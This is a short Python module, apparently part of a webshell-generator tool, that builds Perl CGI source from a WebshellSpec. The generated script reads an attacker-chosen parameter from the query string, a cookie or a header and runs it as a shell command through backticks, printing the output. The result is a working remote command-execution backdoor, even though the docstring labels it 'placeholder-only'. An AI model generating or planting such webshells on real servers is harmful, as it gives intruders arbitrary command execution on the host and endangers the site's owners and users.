"""Perl skeleton builder (placeholder-only, pure)."""

from __future__ import annotations

from ..spec import WebshellSpec

_SAFE = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")


def _param_name(spec: WebshellSpec) -> str:
    raw = (spec.param_name or "").strip()
    return raw if raw and set(raw) <= _SAFE else "__PARAM__"


def build_perl(spec: WebshellSpec) -> str:
    param = _param_name(spec)
    source = (spec.param_source or "GET").upper()
    if source == "COOKIE":
        read = f"cookie('{param}')"
    elif source == "HEADER":
        read = f"http('{param}')"
    else:
        read = f"param('{param}')"
    return f"""#!/usr/bin/perl
use CGI qw(:standard);
my $q = CGI->new;
my $__VAR__ = $q->{read};
print `$__VAR__`;"""
